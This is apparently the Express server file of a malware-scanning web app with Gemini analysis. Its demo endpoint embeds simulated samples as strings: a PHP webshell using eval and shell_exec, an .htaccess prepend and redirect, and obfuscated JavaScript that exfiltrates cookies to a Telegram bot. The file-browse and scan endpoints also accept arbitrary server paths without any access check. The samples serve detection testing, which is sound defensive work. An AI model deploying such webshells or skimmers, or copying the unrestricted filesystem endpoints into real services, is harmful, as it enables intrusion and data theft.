import 'dotenv/config';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';
import express from 'express';
import { fileURLToPath } from 'url';
import { createServer as createViteServer } from 'vite';
import {
  aggregateDirectoryScan,
  analyzeStaticBuffer,
  analyzeStaticUrl,
} from './server/heuristics.ts';
import { runAIThreatAnalysis, runAnalystFollowUpChat } from './server/aiAnalyzer.ts';
import type { AnalystChatMessage, ScanMode } from './src/types/malware.ts';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const PORT = Number(process.env.PORT) || 3000;
const DEFAULT_EXCLUDED_DIRS = new Set([
  'node_modules',
  '.git',
  'dist',
  '.next',
  '.cache',
  'vendor',
  '__pycache__',
]);

function formatGeminiError(err: unknown): { status: number; message: string } {
  const rawMessage = err instanceof Error ? err.message : String(err);
  if (rawMessage.includes('GEMINI_API_KEY')) {
    return { status: 400, message: rawMessage };
  }
  if (rawMessage.includes('403') || rawMessage.includes('PERMISSION_DENIED')) {
    return {
      status: 403,
      message: 'Akses Gemini API ditolak. Periksa API key pada panel Settings > Secrets.',
    };
  }
  if (rawMessage.includes('429') || rawMessage.includes('RESOURCE_EXHAUSTED')) {
    return {
      status: 429,
      message:
        'Kuota Gemini API tercapai sementara. Silakan coba lagi beberapa saat atau periksa kuota di Secrets.',
    };
  }
  return {
    status: 502,
    message: `Analisis AI gagal: ${rawMessage}`,
  };
}

function collectServerDirectoryFiles(params: {
  rootDir: string;
  excludeVendorDirs: boolean;
  maxFiles: number;
  maxBytesPerFile: number;
}): {
  items: { relativePath: string; buffer: Buffer }[];
  skippedFiles: number;
} {
  const items: { relativePath: string; buffer: Buffer }[] = [];
  let skippedFiles = 0;

  function walk(currentDir: string) {
    if (items.length >= params.maxFiles) return;
    let entries: fs.Dirent[];
    try {
      entries = fs.readdirSync(currentDir, { withFileTypes: true });
    } catch {
      skippedFiles++;
      return;
    }

    for (const entry of entries) {
      if (items.length >= params.maxFiles) {
        skippedFiles++;
        continue;
      }

      const fullPath = path.join(currentDir, entry.name);
      if (entry.isSymbolicLink()) {
        skippedFiles++;
        continue;
      }

      if (entry.isDirectory()) {
        if (params.excludeVendorDirs && DEFAULT_EXCLUDED_DIRS.has(entry.name)) {
          continue;
        }
        walk(fullPath);
      } else if (entry.isFile()) {
        try {
          const stat = fs.statSync(fullPath);
          if (stat.size === 0 || stat.size > params.maxBytesPerFile) {
            skippedFiles++;
            continue;
          }
          const buffer = fs.readFileSync(fullPath);
          const relativePath = path.relative(params.rootDir, fullPath) || entry.name;
          items.push({ relativePath: relativePath.replace(/\\/g, '/'), buffer });
        } catch {
          skippedFiles++;
        }
      }
    }
  }

  walk(params.rootDir);
  return { items, skippedFiles };
}

async function startServer() {
  const app = express();
  app.use(express.json({ limit: '25mb' }));

  app.get('/api/health', (_req, res) => {
    res.json({ ok: true });
  });

  app.get('/api/server-fs/browse', (req, res) => {
    try {
      const requested = typeof req.query.path === 'string' && req.query.path.trim()
        ? req.query.path.trim()
        : process.cwd();
      const resolved = path.resolve(requested);

      if (!fs.existsSync(resolved)) {
        res.status(404).json({ error: `Direktori tidak ditemukan: ${resolved}` });
        return;
      }
      const stat = fs.statSync(resolved);
      if (!stat.isDirectory()) {
        res.status(400).json({ error: `Path bukan sebuah direktori: ${resolved}` });
        return;
      }

      const entries = fs.readdirSync(resolved, { withFileTypes: true });
      const directories = entries
        .filter((e) => e.isDirectory() && !e.name.startsWith('.cache'))
        .map((e) => ({
          name: e.name,
          fullPath: path.join(resolved, e.name),
        }))
        .sort((a, b) => a.name.localeCompare(b.name));

      const fileCount = entries.filter((e) => e.isFile()).length;
      const parentPath = path.dirname(resolved);

      const quickPaths = [
        { label: 'Root Server Aplikasi', path: process.cwd() },
        ...(fs.existsSync(path.join(process.cwd(), 'src'))
          ? [{ label: 'Direktori Frontend (src)', path: path.join(process.cwd(), 'src') }]
          : []),
        ...(fs.existsSync(path.join(process.cwd(), 'server'))
          ? [{ label: 'Direktori Backend (server)', path: path.join(process.cwd(), 'server') }]
          : []),
        ...(fs.existsSync('/var/www')
          ? [{ label: 'Web Root (/var/www)', path: '/var/www' }]
          : []),
      ];

      res.json({
        currentPath: resolved,
        parentPath: parentPath !== resolved ? parentPath : null,
        directories,
        fileCount,
        quickPaths,
      });
    } catch (err) {
      res.status(403).json({
        error: err instanceof Error ? err.message : 'Tidak dapat membaca direktori server.',
      });
    }
  });

  app.post('/api/scan/directory-server', async (req, res) => {
    try {
      const { targetPath, excludeVendorDirs = true, maxFiles = 300 } = req.body as {
        targetPath?: string;
        excludeVendorDirs?: boolean;
        maxFiles?: number;
      };

      const rawPath = (targetPath || process.cwd()).trim();
      const resolved = path.resolve(rawPath);

      if (!fs.existsSync(resolved)) {
        res.status(404).json({ error: `Direktori server tidak ditemukan: ${resolved}` });
        return;
      }
      if (!fs.statSync(resolved).isDirectory()) {
        res.status(400).json({ error: `Target bukan merupakan direktori: ${resolved}` });
        return;
      }

      const safeMaxFiles = Math.min(Math.max(10, Number(maxFiles) || 300), 600);
      const { items, skippedFiles } = collectServerDirectoryFiles({
        rootDir: resolved,
        excludeVendorDirs: Boolean(excludeVendorDirs),
        maxFiles: safeMaxFiles,
        maxBytesPerFile: 2 * 1024 * 1024,
      });

      if (items.length === 0) {
        res.status(400).json({
          error: 'Tidak ada berkas yang dapat dipindai di dalam direktori tersebut (kosong atau terfilter).',
        });
        return;
      }

      const { summary, aggregateStatic, aiContextText } = aggregateDirectoryScan(
        resolved,
        items,
        skippedFiles
      );

      let aiReport = null;
      let aiError: string | null = null;
      let modelUsed: string | undefined;

      try {
        const aiResult = await runAIThreatAnalysis({
          mode: 'directory-server',
          targetName: resolved,
          inspectableContent: aiContextText,
          staticAnalysis: aggregateStatic,
          directorySummary: summary,
        });
        aiReport = aiResult.report;
        modelUsed = aiResult.modelUsed;
      } catch (err) {
        aiError = formatGeminiError(err).message;
      }

      const verdict = aiReport?.verdict ?? aggregateStatic.preliminaryVerdict;
      const riskScore = aiReport?.riskScore ?? aggregateStatic.heuristicScore;

      res.json({
        id: crypto.randomUUID(),
        mode: 'directory-server' as ScanMode,
        targetName: resolved,
        targetPreview: aiContextText.slice(0, 4000),
        scannedAt: new Date().toISOString(),
        quarantined: verdict === 'malicious',
        verdict,
        riskScore,
        staticAnalysis: aggregateStatic,
        directorySummary: summary,
        aiReport,
        aiError,
        modelUsed,
      });
    } catch (err) {
      res.status(500).json({
        error: err instanceof Error ? err.message : 'Gagal memindai direktori server.',
      });
    }
  });

  app.post('/api/scan/directory-local', async (req, res) => {
    try {
      const { rootName, files, skippedFiles = 0 } = req.body as {
        rootName?: string;
        files?: { relativePath: string; contentBase64: string }[];
        skippedFiles?: number;
      };

      if (!Array.isArray(files) || files.length === 0) {
        res.status(400).json({ error: 'Tidak ada berkas dari direktori lokal yang dikirimkan.' });
        return;
      }

      const items = files.slice(0, 400).map((f) => ({
        relativePath: f.relativePath || 'unknown',
        buffer: Buffer.from(f.contentBase64 || '', 'base64'),
      }));

      const folderLabel = (rootName || 'Direktori Lokal PC').trim();
      const { summary, aggregateStatic, aiContextText } = aggregateDirectoryScan(
        folderLabel,
        items,
        Number(skippedFiles) || 0
      );

      let aiReport = null;
      let aiError: string | null = null;
      let modelUsed: string | undefined;

      try {
        const aiResult = await runAIThreatAnalysis({
          mode: 'directory-local',
          targetName: folderLabel,
          inspectableContent: aiContextText,
          staticAnalysis: aggregateStatic,
          directorySummary: summary,
        });
        aiReport = aiResult.report;
        modelUsed = aiResult.modelUsed;
      } catch (err) {
        aiError = formatGeminiError(err).message;
      }

      const verdict = aiReport?.verdict ?? aggregateStatic.preliminaryVerdict;
      const riskScore = aiReport?.riskScore ?? aggregateStatic.heuristicScore;

      res.json({
        id: crypto.randomUUID(),
        mode: 'directory-local' as ScanMode,
        targetName: folderLabel,
        targetPreview: aiContextText.slice(0, 4000),
        scannedAt: new Date().toISOString(),
        quarantined: verdict === 'malicious',
        verdict,
        riskScore,
        staticAnalysis: aggregateStatic,
        directorySummary: summary,
        aiReport,
        aiError,
        modelUsed,
      });
    } catch (err) {
      res.status(500).json({
        error: err instanceof Error ? err.message : 'Gagal memindai direktori lokal.',
      });
    }
  });

  app.post('/api/scan/demo-webroot', async (_req, res) => {
    try {
      const virtualWebroot = [
        {
          relativePath: 'public_html/index.php',
          buffer: Buffer.from(
            `<?php\nrequire_once __DIR__ . '/config/app.php';\necho "Portal Layanan Pelanggan";\n`,
            'utf8'
          ),
        },
        {
          relativePath: 'public_html/config/app.php',
          buffer: Buffer.from(
            `<?php\nreturn ['app_name' => 'Portal', 'timezone' => 'Asia/Jakarta'];\n`,
            'utf8'
          ),
        },
        {
          relativePath: 'public_html/.htaccess',
          buffer: Buffer.from(
            `RewriteEngine On\nphp_value auto_prepend_file "/var/www/public_html/uploads/init.php"\nRewriteRule ^(.*)$ https://promo-redirect.example.top/?r=$1 [R=302,L]\n`,
            'utf8'
          ),
        },
        {
          relativePath: 'public_html/uploads/cache-loader.php',
          buffer: Buffer.from(
            `<?php\n// Simulasi pola webshell tersembunyi di folder unggahan\nif (isset($_POST['cmd'])) {\n  eval(base64_decode($_POST['cmd']));\n  shell_exec($_GET['x']);\n}\n`,
            'utf8'
          ),
        },
        {
          relativePath: 'public_html/assets/checkout-helper.js',
          buffer: Buffer.from(
            `// Simulasi skrip skimming cookie/pembayaran terobfuskasi\nconst _0x1a = atob("ZG9jdW1lbnQuY29va2ll");\neval(atob("ZmV0Y2goImh0dHBzOi8vYXBpLnRlbGVncmFtLm9yZy9ib3QxMjM0NTpBQUMvIik="));\n`,
            'utf8'
          ),
        },
      ];

      const { summary, aggregateStatic, aiContextText } = aggregateDirectoryScan(
        '/var/www/public_html (Simulasi)',
        virtualWebroot,
        0
      );

      let aiReport = null;
      let aiError: string | null = null;
      let modelUsed: string | undefined;

      try {
        const aiResult = await runAIThreatAnalysis({
          mode: 'directory-server',
          targetName: '/var/www/public_html (Simulasi)',
          inspectableContent: aiContextText,
          staticAnalysis: aggregateStatic,
          directorySummary: summary,
        });
        aiReport = aiResult.report;
        modelUsed = aiResult.modelUsed;
      } catch (err) {
        aiError = formatGeminiError(err).message;
      }

      const verdict = aiReport?.verdict ?? aggregateStatic.preliminaryVerdict;
      const riskScore = aiReport?.riskScore ?? aggregateStatic.heuristicScore;

      res.json({
        id: crypto.randomUUID(),
        mode: 'directory-server' as ScanMode,
        targetName: '/var/www/public_html (Simulasi)',
        targetPreview: aiContextText.slice(0, 4000),
        scannedAt: new Date().toISOString(),
        quarantined: verdict === 'malicious',
        verdict,
        riskScore,
        staticAnalysis: aggregateStatic,
        directorySummary: summary,
        aiReport,
        aiError,
        modelUsed,
      });
    } catch (err) {
      res.status(500).json({
        error: err instanceof Error ? err.message : 'Gagal menjalankan simulasi direktori web.',
      });
    }
  });

  app.post('/api/scan/script', async (req, res) => {
    try {
      const { label, content } = req.body as { label?: string; content?: string };
      if (!content || typeof content !== 'string' || content.trim().length === 0) {
        res.status(400).json({ error: 'Konten skrip atau payload wajib diisi.' });
        return;
      }
      if (content.length > 500_000) {
        res.status(413).json({ error: 'Panjang skrip melebihi batas 500.000 karakter.' });
        return;
      }

      const targetName = (label || 'cuplikan-skrip.txt').trim();
      const buffer = Buffer.from(content, 'utf8');
      const { analysis, inspectableText } = analyzeStaticBuffer(buffer, targetName);

      let aiReport = null;
      let aiError: string | null = null;
      let modelUsed: string | undefined;

      try {
        const aiResult = await runAIThreatAnalysis({
          mode: 'script',
          targetName,
          inspectableContent: inspectableText,
          staticAnalysis: analysis,
        });
        aiReport = aiResult.report;
        modelUsed = aiResult.modelUsed;
      } catch (err) {
        aiError = formatGeminiError(err).message;
      }

      const verdict = aiReport?.verdict ?? analysis.preliminaryVerdict;
      const riskScore = aiReport?.riskScore ?? analysis.heuristicScore;

      res.json({
        id: crypto.randomUUID(),
        mode: 'script' as ScanMode,
        targetName,
        targetPreview: content.slice(0, 4000),
        scannedAt: new Date().toISOString(),
        quarantined: verdict === 'malicious',
        verdict,
        riskScore,
        staticAnalysis: analysis,
        aiReport,
        aiError,
        modelUsed,
      });
    } catch (err) {
      res.status(500).json({
        error: err instanceof Error ? err.message : 'Terjadi kesalahan saat menganalisis skrip.',
      });
    }
  });

  app.post('/api/scan/url', async (req, res) => {
    try {
      const { url } = req.body as { url?: string };
      if (!url || typeof url !== 'string' || url.trim().length === 0) {
        res.status(400).json({ error: 'Alamat URL wajib diisi.' });
        return;
      }

      const { analysis, normalizedUrl } = analyzeStaticUrl(url);

      let aiReport = null;
      let aiError: string | null = null;
      let modelUsed: string | undefined;

      try {
        const aiResult = await runAIThreatAnalysis({
          mode: 'url',
          targetName: normalizedUrl,
          inspectableContent: `Target URL untuk inspeksi keamanan & phishing: ${normalizedUrl}`,
          staticAnalysis: analysis,
        });
        aiReport = aiResult.report;
        modelUsed = aiResult.modelUsed;
      } catch (err) {
        aiError = formatGeminiError(err).message;
      }

      const verdict = aiReport?.verdict ?? analysis.preliminaryVerdict;
      const riskScore = aiReport?.riskScore ?? analysis.heuristicScore;

      res.json({
        id: crypto.randomUUID(),
        mode: 'url' as ScanMode,
        targetName: normalizedUrl,
        targetPreview: normalizedUrl,
        scannedAt: new Date().toISOString(),
        quarantined: verdict === 'malicious',
        verdict,
        riskScore,
        staticAnalysis: analysis,
        aiReport,
        aiError,
        modelUsed,
      });
    } catch (err) {
      res.status(500).json({
        error: err instanceof Error ? err.message : 'Terjadi kesalahan saat memeriksa URL.',
      });
    }
  });

  app.post('/api/analyze/chat', async (req, res) => {
    try {
      const { question, history, scanContext } = req.body as {
        question?: string;
        history?: AnalystChatMessage[];
        scanContext?: Parameters<typeof runAnalystFollowUpChat>[0]['scanContext'];
      };

      if (!question || !scanContext) {
        res.status(400).json({ error: 'Pertanyaan dan konteks pemindaian wajib disediakan.' });
        return;
      }

      const result = await runAnalystFollowUpChat({
        question: question.trim(),
        history: Array.isArray(history) ? history : [],
        scanContext,
      });

      res.json(result);
    } catch (err) {
      const formatted = formatGeminiError(err);
      res.status(formatted.status).json({ error: formatted.message });
    }
  });

  if (process.env.NODE_ENV !== 'production') {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.resolve(__dirname, 'dist');
    app.use(express.static(distPath));
    app.get('*', (_req, res) => {
      res.sendFile(path.join(distPath, 'index.html'));
    });
  }

  app.listen(PORT, '0.0.0.0', () => {
    console.log(`GardaSiber AI server running on http://0.0.0.0:${PORT}`);
  });
}

startServer();
